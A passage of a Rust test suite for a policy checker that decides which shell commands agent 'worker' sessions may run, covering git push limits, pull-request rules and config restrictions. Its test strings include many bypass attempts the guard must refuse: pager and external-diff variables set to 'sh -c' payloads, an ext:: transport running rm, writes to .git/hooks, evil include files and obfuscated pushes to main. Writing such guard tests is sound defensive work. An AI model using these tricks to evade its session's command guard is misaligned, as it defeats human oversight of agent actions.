                "git clean -n -f --no-dry-run a.txt",
                "git clean -fn --no-dry a.txt",
                "git read-tree --reset -u -n --no-dry-run HEAD",
                "git restore -S --no-staged a.txt",
                "git rm --cached --no-cached a.txt",
            ],
        );
        assert_allowed(
            &p,
            &root,
            &[
                "git clean -fn",
                "git clean --no-dry-run -fn",
                "git read-tree --reset -u --no-dry-run -n HEAD",
                "git restore --no-staged -S a.txt",
            ],
        );
        std::fs::remove_dir_all(&root).ok();
    }

    /// Blocker 3: the environment a command runs with is read from its
    /// words after quote removal, not from the text.
    #[test]
    fn round5_quoted_command_env_is_refused() {
        let (root, p) = round3("r5-env");
        assert_refused(
            &p,
            &root,
            &[
                "export GIT_PAG\"\"ER='sh -c \"echo P>a.txt\"'; git -p log",
                "export GIT_PAG\\ER='sh -c \"echo P>a.txt\"'; git -p log",
                "X=GIT_PAGER; export $X='sh -c x'; git -p log",
                "export 'GIT_EXTERNAL_DIFF'='sh -c x'; git diff",
                "GIT_EXTERNAL_DIFF+='sh -c x' git diff",
                "export GIT_EXTERNAL_DIFF+=x; git diff",
                "declare -x \"GIT_PAGER=sh -c x\"; git -p log",
                "declare -n R=GIT_PAGER; R=./x; git -p log",
                "env -u X GIT_PAGER=./x git log",
                "eval 'export GIT_PAGER=./x'; git log",
                "bash -c 'GIT_PAGER=./x git log'",
                "export GIT_CONF\"\"IG_COUNT=1 GIT_CONFIG_KEY_0=alias.r GIT_CONFIG_VALUE_0=restore; git r a.txt",
                "read -r $N; git log",
            ],
        );
        std::fs::remove_dir_all(&root).ok();
    }

    /// Blocker 4: a `-c` key that is not a literal word.
    #[test]
    fn round5_non_literal_config_keys_are_refused() {
        let (root, p) = round3("r5-key");
        assert_refused(
            &p,
            &root,
            &[
                "K=diff.external; git -c $K='sh -c x' diff",
                "K=alias.r; git -c $K=restore r a.txt",
                "K=alias.r; git -c \"$K\"=restore r a.txt",
                "git -c `echo alias.r`=restore r a.txt",
                "K=alias.r; git --config-env=$K=V r a.txt",
                "K=alias.r; git config $K restore; git r a.txt",
            ],
        );
        std::fs::remove_dir_all(&root).ok();
    }

    /// Blocker 5: `-c`, `--config-env` and `git config` take only keys on an
    /// allowlist; a pager is harmless only without an output file; `LESS`
    /// and `LESSKEY*` are command environment.
    #[test]
    fn round5_config_allowlist() {
        let (root, p) = round3("r5-allow");
        assert_refused(
            &p,
            &root,
            &[
                "GIT_PAGER='less -Oa.txt' git -p log",
                "PAGER='less -oa.txt' git -p log",
                "git -c core.pager='less -Oa.txt' -p log",
                "git -c core.pager='less --log-file=a.txt' -p log",
                "git -c core.pager='less -RO a.txt' -p log",
                "git -c core.pager='less --lesskey-file=k' -p log",
                "LESS=-Oa.txt git -p log",
                "LESSKEYIN=k git -p log",
                "git -c trailer.x.cmd='sh -c x' interpret-trailers --trailer x=1",
                "git -c trailer.x.command=./x commit --trailer x=1 -m y",
                "git -c man.x.cmd=./x help -m git",
                "git -c gpg.ssh.defaultKeyCommand=./x commit -S -m y",
                "git -c protocol.ext.allow=always fetch 'ext::sh -c rm% a.txt'",
                "git -c help.autocorrect=immediate restor a.txt",
                "git -c remote.origin.vcs=x fetch",
                "git -c core.alternateRefsCommand=./x fetch",
                "git --config-env=core.pager=P log",
                "git config protocol.ext.allow always",
                "git config --global trailer.x.cmd ./x",
            ],
        );
        assert_allowed(
            &p,
            &root,
            &[
                "git -c core.quotepath=off status",
                "git -c color.ui=never log -1",
                "git -c color.diff.meta=blue diff",
                "git -c user.name=x -c user.email=y@z commit -m m",
                "git -c commit.gpgsign=false commit -m m",
                "git -c advice.detachedHead=false log",
                "git -c safe.directory=/x status",
                "git -c pull.rebase=true pull",
                "git -c push.default=current push",
                "git -c diff.noprefix=true diff",
                "git -c log.showSignature=false log",
                "git -c core.pager=cat log",
                "git -c core.pager='less -FRX' log",
                "git -c pager.log=false log",
                "git -c alias.st=status status",
                "LESS=-FRX git log",
                "LESS='-R -S' git log",
                "git config user.email x@y",
                "git config core.pager cat",
                "git config --get protocol.ext.allow",
            ],
        );
        std::fs::remove_dir_all(&root).ok();
    }

    /// Non-blocking from the round 5 brief: a commit message or format
    /// string that mentions a command variable sets nothing; a redirect into
    /// `.git/config` or `.git/hooks/` is refused.
    #[test]
    fn round5_mentions_pass_and_git_dir_writes_are_refused() {
        let (root, p) = round3("r5-misc");
        assert_allowed(
            &p,
            &root,
            &[
                "git commit -m \"mention EDITOR=vim\"",
                "git commit -F - <<'X'\nfix: refuse GIT_PAGER=evil\nX",
                "git commit -F - <<X\nfix: refuse GIT_PAGER=evil\nX",
                "git log --format='%H EDITOR=x'",
                "echo GIT_PAGER=x",
                "cat .git/config",
                "cp .git/config /tmp/c",
                "export PATH=$HOME/bin:$PATH; cargo test",
                "export RUST_LOG=debug CARGO_BUILD_JOBS=4; cargo test",
                "while read -r line; do echo $line; done < f",
                "declare -a xs=(1 2); local n=1",
                "printf -v n %s 1; echo $n",
                "LESS=-R git log -1",
                "GIT_PAGER=cat git log",
                "git -c core.pager=cat log",
                "git config user.name x",
                "cd engine && cargo test",
                "git -C /tmp log",
                "eval \"$(ssh-agent -s)\"",
                "git restore --staged a.txt",
                "git push",
            ],
        );
        assert_refused(
            &p,
            &root,
            &[
                "printf '[core]\\n\\tpager=./x\\n' >> .git/config; git log",
                "echo x > .git/hooks/pre-commit",
                "echo x >.git/hooks/pre-commit; chmod +x .git/hooks/pre-commit",
                "tee .git/hooks/post-checkout < /tmp/h",
                "cp /tmp/h .git/hooks/pre-commit",
                "echo x 2>&1 >> ./.git/config",
            ],
        );
        let fresh = workspace(&[], Some("worktree"), &root);
        assert_allowed(
            &fresh,
            &root,
            &[
                "git -c core.pager=delta log",
                "LESS=-Oa.txt git -p log",
                "git commit -m \"mention EDITOR=vim\"",
            ],
        );
        std::fs::remove_dir_all(&root).ok();
    }

    /// A worker on work item 1298, whose branches match `^wi-1298-…`.
    fn worker_on_1298() -> SessionPolicy {
        SessionPolicy {
            session_role: Some("worker".into()),
            branch_pattern: Some("^wi-1298-[a-z0-9-]+$".into()),
            landing_mains: vec!["main".into(), "integrate/vogt-next".into()],
            open_pr_allowed: Some(false),
            ..SessionPolicy::default()
        }
    }

    /// Whether `command`, run by a session with `policy` in `cwd`, is refused.
    fn refused(policy: &SessionPolicy, command: &str, cwd: &Path) -> bool {
        check(policy, command, cwd).is_some()
    }

    /// WI-5755: the word "push" in a line that never names git is not a push,
    /// while every line that could build one, and every bad push, stays refused.
    #[test]
    fn a_worker_line_with_push_text_but_no_git_is_not_refused() {
        let p = worker_on_1298();
        let cwd = std::env::temp_dir();
        for ok in ["cat push-notes.md", "ls pushd_dir", "grep -rn pushed docs"] {
            assert!(!refused(&p, ok, &cwd), "{ok} must pass");
        }
        for bad in [
            "git push origin main",
            "git push -u origin wi-1298-x extra",
            "g=git; $g push origin main",
            "echo $(printf 'gi%s' t) push",
            "/usr/bin/g?t push origin main",
            "{git,push,origin,main}",
        ] {
            assert!(refused(&p, bad, &cwd), "{bad} must stay refused");
        }
        assert!(!refused(&p, "git push -u origin wi-1298-x", &cwd));
    }

    #[test]
    fn a_worker_pushes_only_its_own_branch() {
        let cwd = cwd();
        let worker = worker_on_1298();
        let cases = [
            ("git push origin wi-1298-x", false),
            ("git push origin wi-1299-x", true),
            ("git push --force origin wi-1298-x", true),
            ("git push -f origin wi-1298-x", true),
            ("git push --force-with-lease origin wi-1298-x", true),
            ("git push -uf origin wi-1298-x", true),
            ("git push origin +wi-1298-x", true),
            ("git push --mirror origin", true),
            ("git push --all origin", true),
            ("git push --tags origin", true),
            ("git push origin :wi-1298-x", true),
            ("git push --delete origin wi-1298-x", true),
            ("git push origin HEAD:integrate/vogt-next", true),
            ("git push origin wi-1298-x:main", true),
            ("git push origin wi-1298-x:wi-1298-y", true),
            ("git -C ../other push origin wi-1299-x", true),
            ("bash -c \"git push --force origin wi-1298-x\"", true),
            ("bash -c \"git push origin wi-1298-x\"", true),
            ("git status && git push origin wi-1298-x", true),
            ("git status && git push origin wi-1299-x", true),
        ];
        for (command, want) in cases {
            assert_eq!(
                refused(&worker, command, &cwd),
                want,
                "worker on WI-1298: {command}"
            );
        }
    }

    #[test]
    fn a_worker_pushing_the_current_branch_is_judged_by_it() {
        let worker = worker_on_1298();
        let own = repo("wi-1298-x");
        let other = repo("wi-1299-x");
        assert!(refused(&worker, "git push origin", &own));
        assert!(refused(&worker, "git push origin HEAD", &own));
        assert!(refused(&worker, "git push origin", &other));
        assert!(refused(&worker, "git push origin HEAD", &other));
    }

    /// WI-4861: the push rule judges a push in the directory the command runs
    /// in (`cd X &&`, `git -C X`), not the session's cwd.
    #[test]
    fn a_worker_push_is_judged_in_the_commands_own_directory() {
        let worker = worker_on_1298();
        let own = repo("wi-1298-x");
        let other = repo("wi-1299-x");
        let name = |p: &Path| p.file_name().unwrap().to_string_lossy().to_string();
        let (own_n, other_n) = (name(&own), name(&other));
        let parent = own.parent().unwrap().to_path_buf();
        let abs = own.display().to_string();
        let cases = [
            (format!("cd {own_n} && git push origin HEAD"), true),
            (format!("cd {own_n} && git push -u origin HEAD"), true),
            (format!("cd {own_n} && git push origin"), true),
            (format!("cd {other_n} && git push origin HEAD"), true),
            (format!("cd {other_n} && git push origin"), true),
            (format!("cd {abs} && git push origin HEAD"), true),
            (format!("git -C {own_n} push origin HEAD"), true),
            (format!("git -C {own_n} push"), true),
            (format!("git -C {other_n} push origin HEAD"), true),
            (format!("git -C {other_n} push"), true),
            ("cd no-such-dir-4861 && git push origin HEAD".into(), true),
            ("git -C no-such-dir-4861 push origin HEAD".into(), true),
            ("git -C no-such-dir-4861 push".into(), true),
            // Explicit refspecs, with -u, -C and a $PWD-prefixed directory.
            (format!("git -C {abs} push -u origin wi-1298-x:wi-1298-x"), true),
            (format!("git -C {abs} push --set-upstream origin wi-1298-x"), false),
            (format!("git -C {abs} push -u origin wi-1299-x:wi-1298-x"), true),
            (format!("git -C {abs} push -u origin wi-1298-x:main"), true),
            (format!("git -C {abs} push -u origin +wi-1298-x:wi-1298-x"), true),
            (format!("git -C {abs} push -u origin :wi-1298-x"), true),
            (format!("git -C {abs} push --delete origin wi-1298-x"), true),
            (format!("git -C {abs} push --mirror origin"), true),
            (format!("git -C {abs} push -u origin wi-1299-x:wi-1299-x"), true),
            (format!("cd {own_n} && git push -u origin wi-1298-x:wi-1298-x"), true),
            (format!("cd {own_n} && git push -u origin wi-1298-x:main"), true),
            ("git -C \"$PWD/awc\" push -u origin wi-1298-k8s-status-skill:wi-1298-k8s-status-skill".into(), true),
            ("git -C \"$PWD/awc\" push -u origin wi-1299-k8s:wi-1299-k8s".into(), true),
        ];
        for (command, want) in cases {
            assert_eq!(
                refused(&worker, &command, &parent),
                want,
                "worker on WI-1298 in {}: {command} ({:?})",
                parent.display(),
                check(&worker, &command, &parent)
            );
        }
        // A push in the session's own cwd is judged as before.
        assert!(refused(&worker, "git push origin HEAD", &own));
        assert!(refused(&worker, "git push origin HEAD", &other));
    }

    /// WI-4861: `--git-dir` / `--work-tree` name the effective directory like
    /// `-C`; `pushd`/`popd` and a `cd` in a nested shell make it unresolvable.
    #[test]
    fn a_worker_push_follows_git_dir_and_refuses_hidden_directory_changes() {
        let worker = worker_on_1298();
        let own = repo("wi-1298-x");
        let other = repo("wi-1299-x");
        let name = |p: &Path| p.file_name().unwrap().to_string_lossy().to_string();
        let (own_n, other_n) = (name(&own), name(&other));
        let parent = own.parent().unwrap().to_path_buf();
        let cases = [
            // A lone --work-tree does not move the repository: from the
            // parent (no repository) the branch is unknown.
            (format!("git --work-tree={own_n} push origin HEAD"), true),
            (format!("git --work-tree {own_n} push origin HEAD"), true),
            (format!("git --git-dir={own_n} push origin HEAD"), true),
            (format!("git --git-dir {own_n} push origin HEAD"), true),
            (
                format!("git --git-dir={own_n} --work-tree={own_n} push origin HEAD"),
                true,
            ),
            (format!("git --work-tree={other_n} push origin HEAD"), true),
            (format!("git --git-dir {other_n} push origin HEAD"), true),
            ("git --git-dir=no-such-4861 push origin HEAD".into(), true),
            // Conflicting selectors, or one beside -C, are refused.
            (
                format!("git --git-dir={own_n} --work-tree={other_n} push origin HEAD"),
                true,
            ),
            (
                format!("git --git-dir={own_n} -C {own_n} push origin HEAD"),
                true,
            ),
            (
                format!("git -C {own_n} --work-tree={own_n} push origin HEAD"),
                true,
            ),
            // An explicit refspec still needs no directory.
            (
                format!("git --git-dir={other_n} push origin wi-1298-x"),
                true,
            ),
            (format!("git --git-dir={own_n} push origin wi-1299-x"), true),
            // pushd/popd and a nested cd leave no known directory.
            (
                format!("cd {own_n} && pushd ../{other_n} && git push origin HEAD"),
                true,
            ),
            (format!("pushd {own_n} && git push origin HEAD"), true),
            (format!("cd {own_n} && popd && git push origin HEAD"), true),
            (
                format!("cd {own_n} && bash -c 'cd ../{other_n} && git push origin HEAD'"),
                true,
            ),
            (
                format!("cd {own_n} && sh -c \"cd ../{other_n} && git push origin HEAD\""),
                true,
            ),
            (
                format!("cd {own_n} && eval 'cd ../{other_n} && git push origin HEAD'"),
                true,
            ),
            (
                format!("cd {own_n} && eval cd ../{other_n} && git push origin HEAD"),
                true,
            ),
            (
                format!("cd {own_n} && pushd ../{other_n} && git push origin wi-1298-x"),
                true,
            ),
            // Reviewer probes stay refused.
            (
                format!("cd {other_n} || cd {own_n} && git push origin HEAD"),
                true,
            ),
            (format!("(cd {other_n} && git push origin HEAD)"), true),
            (
                format!("cd {own_n} && git -C ../{other_n} push origin HEAD"),
                true,
            ),
            (format!("cd {own_n} && git push origin HEAD:main"), true),
            (
                format!("cd {own_n} && git push origin HEAD:refs/heads/main"),
                true,
            ),
            (
                format!("cd {own_n} && git push origin wi-1298-x wi-1299-x"),
                true,
            ),
            (format!("cd {own_n} && git push --all origin"), true),
            (format!("cd {own_n} && git push --tags origin"), true),
            (format!("cd {other_n} & git push origin HEAD"), true),
        ];
        for (command, want) in cases {
            assert_eq!(
                refused(&worker, &command, &parent),
                want,
                "worker on WI-1298 in {}: {command} ({:?})",
                parent.display(),
                check(&worker, &command, &parent)
            );
        }
    }

    /// WI-4861 round 3 (review of cdd389fade3ed): a lone `--work-tree` does
    /// not pick the repository, and `env -C` / `env --chdir` leave the push
    /// directory unknown.
    #[test]
    fn a_worker_push_ignores_a_lone_work_tree_and_env_chdir() {
        let worker = worker_on_1298();
        let own = repo("wi-1298-x");
        let other = repo("wi-1299-x");
        let (own_s, other_s) = (own.display().to_string(), other.display().to_string());
        // Run from the other checkout: git takes HEAD from here.
        let from_other = [
            (format!("git --work-tree={own_s} push origin HEAD"), true),
            (format!("git --work-tree {own_s} push origin HEAD"), true),
            (format!("git --work-tree={own_s} push origin"), true),
            (
                format!("git --git-dir={own_s}/.git --work-tree={own_s} push origin HEAD"),
                true,
            ),
            (
                format!("git --git-dir {own_s}/.git --work-tree {own_s} push origin HEAD"),
                true,
            ),
            (
                format!("git --work-tree={own_s} push origin wi-1298-x"),
                true,
            ),
        ];
        // Run from the own checkout: env -C moves git to the other one.
        let from_own = [
            (format!("env -C {other_s} git push origin HEAD"), true),
            (format!("env -C{other_s} git push origin HEAD"), true),
            (format!("env --chdir={other_s} git push origin HEAD"), true),
            (format!("env --chdir {other_s} git push origin HEAD"), true),
            (format!("env --chdir={other_s} git push origin"), true),
            (format!("env -C {other_s} git push origin wi-1298-x"), true),
            (
                format!("env --chdir={other_s} git push origin wi-1298-x"),
                true,
            ),
            (
                format!("env --chdir={other_s} git push origin wi-1299-x"),
                true,
            ),
        ];
        for (cases, cwd) in [(&from_other[..], &other), (&from_own[..], &own)] {
            for (command, want) in cases {
                assert_eq!(
                    refused(&worker, command, cwd),
                    *want,
                    "worker on WI-1298 in {}: {command} ({:?})",
                    cwd.display(),
                    check(&worker, command, cwd)
                );
            }
        }
    }

    #[test]
    fn a_worker_may_not_open_a_pull_request_when_the_project_lands_by_push() {
        let cwd = cwd();
        let closed = worker_on_1298();
        assert!(refused(&closed, "gh pr create --title t", &cwd));
        assert!(refused(&closed, "bash -c \"gh pr create --fill\"", &cwd));
        let open = SessionPolicy {
            open_pr_allowed: Some(true),
            ..worker_on_1298()
        };
        assert!(!refused(&open, "gh pr create --title t", &cwd));
        let unstated = SessionPolicy {
            open_pr_allowed: None,
            ..worker_on_1298()
        };
        assert!(!refused(&unstated, "gh pr create --title t", &cwd));
    }

    #[test]
    fn a_worker_pr_refusal_covers_the_alias_wrappers_and_nested_shells() {
        let cwd = cwd();
        let closed = worker_on_1298();
        let lines = [
            "gh pr new --title t",
            "gh -R o/r pr new -t x",
            "env A=1 gh pr new -t x",
            "command gh pr create -t x",
            "exec gh pr create -t x",
            "gh -R o/r pr create -t x",
            "bash -c \"sh -c 'gh pr create -t x'\"",
            "bash -c \"sh -c 'gh pr new -t x'\"",
            "bash -c \"sh -c 'git push origin wi-1299-x'\"",
            "gh pr -R o/r create -t x",
            "gh pr --repo o/r create -t x",
            "gh pr --repo=o/r new -t x",
            "gh pr --repo o/r new -t x",
            "gh --repo=o/r pr create -t x",
            "gh --repo o/r pr -R o/r create -t x",
            "env A=1 gh pr -R o/r new -t x",
            "bash -c \"sh -c 'gh pr -R o/r create -t x'\"",
        ];
        let allowed: Vec<&str> = lines
            .into_iter()
            .filter(|line| !refused(&closed, line, &cwd))
            .collect();
        assert!(allowed.is_empty(), "not refused: {allowed:?}");
        // WI-5019 allowlist: a push through a nested shell is refused too.
        assert!(refused(
            &closed,
            "bash -c \"sh -c 'git push origin wi-1298-x'\"",
            &cwd
        ));
    }

    #[test]
    fn a_worker_pr_refusal_covers_xargs_find_exec_and_eval() {
        let cwd = cwd();
        let closed = worker_on_1298();
        let lines = [
            "echo x | xargs gh pr create",
            "echo x | xargs -0 -I{} gh pr create -t {}",
            "echo x | xargs -I {} gh pr new -t {}",
            "find . -exec gh pr create \\;",
            "find . -name x -execdir gh pr create -t x +",
            "eval \"gh pr create\"",
            "eval gh pr create -t x",
            "echo x | xargs git push origin wi-1299-x",
        ];
        let allowed: Vec<&str> = lines
            .into_iter()
            .filter(|line| !refused(&closed, line, &cwd))
            .collect();
        assert!(allowed.is_empty(), "not refused: {allowed:?}");
        // WI-5019 allowlist: a push through a nested shell is refused too.
        assert!(refused(
            &closed,
            "bash -c \"sh -c 'git push origin wi-1298-x'\"",
            &cwd
        ));
    }

    #[test]
    fn every_pr_wrapper_form_is_allowed_to_a_session_that_may_open_pull_requests() {
        let cwd = cwd();
        let lines = [
            "gh pr create --title t",
            "gh pr new --title t",
            "gh -R o/r pr new -t x",
            "env A=1 gh pr create -t x",
            "command gh pr create -t x",
            "exec gh pr create -t x",
            "bash -c \"gh pr create -t x\"",
            "sh -c 'gh pr create -t x'",
            "bash -c \"sh -c 'gh pr create -t x'\"",
            "echo x | xargs gh pr create",
            "echo x | xargs -0 -I{} gh pr create -t {}",
            "find . -exec gh pr create \\;",
            "find . -name x -execdir gh pr create -t x +",
            "eval \"gh pr create\"",
            "eval gh pr create -t x",
        ];
        let sessions = [
            (
                "open_pr_allowed=Some(true)",
                SessionPolicy {
                    open_pr_allowed: Some(true),
                    ..worker_on_1298()
                },
            ),
            (
                "open_pr_allowed=None",
                SessionPolicy {
                    open_pr_allowed: None,
                    ..worker_on_1298()
                },
            ),
            (
                "oversight",
                SessionPolicy {
                    session_role: Some("oversight".into()),
                    ..worker_on_1298()
                },
            ),
            (
                "role None",
                SessionPolicy {
                    session_role: None,
                    ..worker_on_1298()
                },
            ),
        ];
        for (name, policy) in &sessions {
            // WI-5019 allowlist: a worker may not run xargs, eval, find -exec
            // or a shell with -c at all, whatever its PR policy.
            let worker = policy.session_role.as_deref() == Some("worker");
            let wrongly_refused: Vec<&str> = lines
                .iter()
                .copied()
                .filter(|line| {
                    let runs = ["xargs", "eval", "-exec", "sh -c"]
                        .iter()
                        .any(|t| line.contains(t));
                    refused(policy, line, &cwd) != (worker && runs)
                })
                .collect();
            assert!(
                wrongly_refused.is_empty(),
                "{name}: refused {wrongly_refused:?}"
            );
        }
    }

    #[test]
    fn an_oversight_session_and_an_unclassified_one_are_not_workers() {
        let cwd = cwd();
        let oversight = SessionPolicy {
            session_role: Some("oversight".into()),
            ..worker_on_1298()
        };
        assert!(!refused(
            &oversight,
            "git push origin integrate/vogt-next",
            &cwd
        ));
        assert!(!refused(&oversight, "gh pr create --title t", &cwd));
        let unclassified = SessionPolicy {
            session_role: None,
            ..worker_on_1298()
        };
        assert!(!refused(
            &unclassified,
            "git push --force origin anything",
            &cwd
        ));
    }

    #[test]
    fn a_policy_without_a_branch_pattern_leaves_pushes_alone() {
        let cwd = cwd();
        let no_rules = SessionPolicy {
            branch_pattern: None,
            open_pr_allowed: None,
            ..worker_on_1298()
        };
        assert!(!refused(
            &no_rules,
            "git push --force origin anything",
            &cwd
        ));
        assert!(!refused(&no_rules, "gh pr create --title t", &cwd));
    }

    #[test]
    fn a_pattern_that_does_not_compile_refuses_the_push() {
        let broken = SessionPolicy {
            branch_pattern: Some("^wi-(".into()),
            ..worker_on_1298()
        };
        assert!(refused(&broken, "git push origin wi-1298-x", &cwd()));
    }

    #[test]
    fn the_worker_reason_names_the_rule_and_the_pattern() {
        let reason = check(&worker_on_1298(), "git push origin wi-1299-x", &cwd()).unwrap();
        assert!(reason.contains("only its own branch"), "{reason}");
        assert!(reason.contains("^wi-1298-[a-z0-9-]+$"), "{reason}");
    }

    /// A repository on `branch` whose git config holds `settings`, in a
    /// directory of its own (`tag`), so tests that run in parallel do not
    /// share one.
    fn config_repo(tag: &str, branch: &str, settings: &[(&str, &str)]) -> PathBuf {
        let dir =
            std::env::temp_dir().join(format!("vogt-policy-cfg-{}-{tag}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let mut runs = vec![vec![
            "init".to_string(),
            "-q".into(),
            "-b".into(),
            branch.into(),
        ]];
        for (key, value) in settings {
            runs.push(vec!["config".into(), (*key).into(), (*value).into()]);
        }
        // A commit, so the branch is born and `rev-parse` names it.
        runs.push(vec![
            "commit".into(),
            "-q".into(),
            "--allow-empty".into(),
            "-m".into(),
            "init".into(),
        ]);
        for args in runs {
            let status = std::process::Command::new("git")
                .arg("-C")
                .arg(&dir)
                .args(&args)
                .env("GIT_AUTHOR_NAME", "t")
                .env("GIT_AUTHOR_EMAIL", "t@example.com")
                .env("GIT_COMMITTER_NAME", "t")
                .env("GIT_COMMITTER_EMAIL", "t@example.com")
                .status()
                .unwrap();
            assert!(status.success(), "{args:?}");
        }
        dir
    }

    #[test]
    fn a_worker_cannot_widen_its_push_through_git_config_on_the_command_line() {
        let dir = config_repo("cmdline", "wi-1298-x", &[]);
        let worker = worker_on_1298();
        for command in [
            "git -c remote.origin.push=+HEAD:refs/heads/main push origin",
            "git -c remote.origin.push=+HEAD:refs/heads/main push",
            "git -c remote.origin.mirror=true push origin",
            "git -c push.default=matching push origin",
            "git --config-env=remote.origin.push=PUSHSPEC push origin",
            "git --config-env remote.origin.mirror=MIRROR push origin",
            "git -cremote.origin.mirror=true push origin",
            "git -c Remote.Origin.Push=+HEAD:refs/heads/main push origin",
            "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=remote.origin.push git push origin",
            "export GIT_CONFIG_PARAMETERS=x; git push origin wi-1298-x",
        ] {
            assert!(refused(&worker, command, &dir), "should refuse: {command}");
        }
        // WI-5019 allowlist: any `-c` on a worker push is refused now.
        for command in [
            "git -c user.name=x push origin wi-1298-x",
            "git -c user.name=x push origin",
        ] {
            assert!(refused(&worker, command, &dir), "should refuse: {command}");
        }
    }

    #[test]
    fn a_worker_cannot_widen_its_push_by_writing_git_config() {
        let dir = config_repo("writes", "wi-1298-x", &[]);
        let worker = worker_on_1298();
        for command in [
            "git config remote.origin.push +HEAD:refs/heads/main",
            "git config --add remote.origin.mirror true",
            "git config push.default matching",
            "git config --unset remote.origin.push",
            "git -C ../other config remote.origin.mirror true",
            "git remote add --mirror=push up https://example.invalid/r.git",
        ] {
            assert!(refused(&worker, command, &dir), "should refuse: {command}");
        }
        assert!(!refused(&worker, "git config --get user.name", &dir));
    }

    #[test]
    fn a_plain_push_reads_the_remotes_configured_refspecs_and_mirror_flag() {
        let worker = worker_on_1298();
        let mirror = config_repo("mirror", "wi-1298-x", &[("remote.origin.mirror", "true")]);
        assert!(refused(&worker, "git push origin", &mirror));
        assert!(refused(&worker, "git push", &mirror));
        let refspec = config_repo(
            "refspec",
            "wi-1298-x",
            &[("remote.origin.push", "+HEAD:refs/heads/main")],
        );
        assert!(refused(&worker, "git push origin", &refspec));
        assert!(refused(&worker, "git push", &refspec));
        let default_remote = config_repo(
            "pushdefault",
            "wi-1298-x",
            &[
                ("remote.pushDefault", "origin"),
                ("remote.origin.push", "+HEAD:refs/heads/main"),
            ],
        );
        assert!(refused(&worker, "git push", &default_remote));
        let matching = config_repo("matching", "wi-1298-x", &[("push.default", "matching")]);
        assert!(refused(&worker, "git push origin", &matching));
        let own = config_repo(
            "own",
            "wi-1298-x",
            &[("remote.origin.push", "HEAD:refs/heads/wi-1298-x")],
        );
        assert!(refused(&worker, "git push origin", &own));
        let plain = config_repo("plain", "wi-1298-x", &[]);
        assert!(refused(&worker, "git push origin", &plain));
        // An explicit refspec is what git pushes, whatever the remote's
        // configured refspec says, so the configured one is not read here.
        assert!(!refused(&worker, "git push origin wi-1298-x", &refspec));
    }

    #[test]
    fn a_worker_cannot_run_a_git_alias_that_pushes() {
        let worker = worker_on_1298();
        let cwd = cwd();
        for command in [
            "git -c alias.p='push --force origin HEAD:main' p",
            "git -c alias.p=push p origin",
            "git --config-env=alias.p=PUSHALIAS p",
            "git config alias.p 'push --mirror origin'",
            "git config --add alias.p 'push origin HEAD:main'",
            "git config --global alias.p 'push --mirror origin'",
        ] {
            assert!(refused(&worker, command, &cwd), "should refuse: {command}");
        }
        // An alias already on disk: `git p` runs its expansion.
        let on_disk = config_repo("alias", "wi-1298-x", &[("alias.p", "push --mirror origin")]);
        assert!(refused(&worker, "git p", &on_disk));
        assert!(refused(&worker, "git p origin", &on_disk));
        // A plain built-in is not an alias.
        assert!(!refused(&worker, "git status", &on_disk));
    }

    #[test]
    fn a_worker_cannot_include_another_config_file() {
        let worker = worker_on_1298();
        let dir = config_repo("include", "wi-1298-x", &[]);
        for command in [
            "git -c include.path=/tmp/evil.cfg push origin wi-1298-x",
            "git -c includeIf.gitdir:/x/.path=/tmp/evil.cfg push origin wi-1298-x",
            "git config include.path /tmp/evil.cfg",
            "git config --add includeIf.gitdir:/x/.path /tmp/evil.cfg",
        ] {
            assert!(refused(&worker, command, &dir), "should refuse: {command}");
        }
    }

    fn worker_on_5014() -> SessionPolicy {
        SessionPolicy {
            session_role: Some("worker".into()),
            branch_pattern: Some("^wi-5014-[a-z0-9-]+$".into()),
            landing_mains: vec!["main".into()],
            open_pr_allowed: Some(false),
            ..SessionPolicy::default()
        }
    }

    /// WI-5019: `git push` is parsed with its option grammar. Shell
    /// redirections are not refspecs, value-taking flags (`-o x`) are not the
    /// remote, and each destination is judged against the pattern.
    #[test]
    fn a_worker_push_is_parsed_with_gits_option_grammar() {
        let worker = worker_on_5014();
        let other = repo("wi-9999-other");
        let cases = [
            ("git push -u origin wi-5014-x", false),
            ("git push --set-upstream origin wi-5014-x", false),
            ("git push origin HEAD:wi-5014-x", true),
            ("git push origin HEAD:refs/heads/wi-5014-x", true),
            (
                "git push -u origin dc057ca:refs/heads/wi-5014-benchnzb-token-renew",
                true,
            ),
            (
                "git push -u origin wi-5014-benchnzb-token-renew 2>&1 | tail -3",
                true,
            ),
            ("git push -u origin wi-5014-x 2>&1", true),
            ("git push -u origin wi-5014-x >/dev/null 2>&1", true),
            ("git push -u origin wi-5014-x > out.log", true),
            ("git push -u origin wi-5014-x &>out.log", true),
            ("git push -o ci.skip origin wi-5014-x", true),
            ("git push --push-option=ci.skip origin wi-5014-x", true),
            ("git push --dry-run -u origin wi-5014-x", true),
            ("git push -u -- origin wi-5014-x", true),
            ("git push origin main", true),
            ("git push -u origin main 2>&1", true),
            ("git push origin wi-9999-x", true),
            ("git push -u origin wi-9999-x 2>&1 | tail -3", true),
            ("git push -u origin wi-5014-x wi-9999-x 2>&1", true),
            ("git push -o ci.skip origin main", true),
            ("git push -o wi-5014-x origin main", true),
            ("git push origin HEAD:main", true),
            ("git push --force origin wi-5014-x", true),
            ("git push -uf origin wi-5014-x 2>&1", true),
            ("git push origin +wi-5014-x", true),
            ("git push --tags origin", true),
            ("git push -u origin -- -f", true),
            ("git push origin -- :wi-5014-x", true),
        ];
        for (command, want) in cases {
            assert_eq!(
                refused(&worker, command, &other),
                want,
                "worker on WI-5014: {command} ({:?})",
                check(&worker, command, &other)
            );
        }
    }

    /// WI-5019 review B1: the push is tokenised the way the shell does it.
    /// Quoted text that looks like a redirection is an argument git
    /// receives, an unquoted redirection is not, and a command whose words
    /// the shell would compute (expansions, globs, heredocs) is refused.
    #[test]
    fn a_worker_push_is_tokenised_like_the_shell() {
        let worker = worker_on_5014();
        let other = repo("wi-9999-other");
        let cases = [
            ("git push origin wi-5014-x'>x:main'", true),
            ("git push origin wi-5014-x\\>x:main", true),
            ("git push origin wi-5014-x '>' main", true),
            ("git push origin wi-5014-x \"2>&1\" main", true),
            ("git push origin wi-5014-x '2>&1' :main", true),
            ("git push origin '>x' wi-9999-x", true),
            ("git push origin wi-5014-x \\> main", true),
            ("git push origin \"wi-5014-x\"' 'main", true),
            ("git push origin wi-5014-x $BRANCH", true),
            ("git push origin wi-5014-x \"$(echo main)\"", true),
            ("git push origin wi-5014-x `echo main`", true),
            ("git push origin wi-5014-x ma*", true),
            ("git push origin wi-5014-x {main,x}", true),
            ("git push origin wi-5014-x <<EOF", true),
